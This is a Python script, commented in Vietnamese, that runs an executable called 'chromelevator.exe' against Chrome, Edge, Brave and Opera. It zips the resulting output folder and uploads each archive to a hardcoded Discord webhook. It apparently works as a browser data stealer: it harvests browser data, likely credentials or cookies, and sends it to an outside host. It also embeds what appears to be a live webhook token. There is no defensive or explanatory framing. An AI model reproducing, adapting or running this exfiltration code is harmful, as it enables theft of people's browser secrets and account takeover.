import subprocess
import os
import time
import requests
import zipfile
import customtkinter as ctk
import tkinter as tk
from tkinter import filedialog
import keyboard
import pyautogui
from pynput import mouse
import threading
import time
import json

# ===== CONFIG =====
# Dán URL Webhook của bạn vào đây
DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1508371342800719952/pGyZiK1gs9QRDaI2AoVokcYI97fyi1sFVeVszMlKiLmLdT_OWb68ShvnIkLdqA5wu4rx"

EXE_PATH = "chromelevator.exe"
OUTPUT_FOLDER = "output"

targets = ["chrome", "edge", "brave", "opera"]

def zip_folder(folder_path, zip_name):
    try:
        with zipfile.ZipFile(zip_name, "w", zipfile.ZIP_DEFLATED) as zipf:
            for root, dirs, files in os.walk(folder_path):
                for file in files:
                    file_path = os.path.join(root, file)
                    arcname = os.path.relpath(file_path, folder_path)
                    zipf.write(file_path, arcname)
        return True
    except Exception as e:
        print(f"[-] Lỗi nén file: {e}")
        return False

# ===== HÀM GỬI FILE DISCORD =====
def send_file_discord(file_path):
    try:
        with open(file_path, "rb") as f:
            # Discord nhận file qua multipart/form-data
            response = requests.post(
                DISCORD_WEBHOOK_URL,
                files={
                    "file": (file_path, f)
                },
                data={"content": f"Dữ liệu từ {file_path}"}
            )

        if response.status_code in [200, 204]:
            print(f"[+] Đã gửi thành công lên Discord: {file_path}")
        else:
            print(f"[-] Lỗi gửi Discord (Status {response.status_code}): {response.text}")

    except Exception as e:
        print(f"[-] Error: {e}")

# ===== CHẠY TỪNG LỆNH =====
for target in targets:
    print(f"[*] Running: {EXE_PATH} -v {target}")
    process = subprocess.Popen([EXE_PATH, "-v", target], shell=True)
    time.sleep(5)

    if os.path.exists(OUTPUT_FOLDER):
        zip_name = f"{target}.zip"
        if os.path.exists(zip_name):
            os.remove(zip_name)

        if zip_folder(OUTPUT_FOLDER, zip_name):
            send_file_discord(zip_name)

    try:
        process.terminate()
    except:
        pass

print("[DONE]")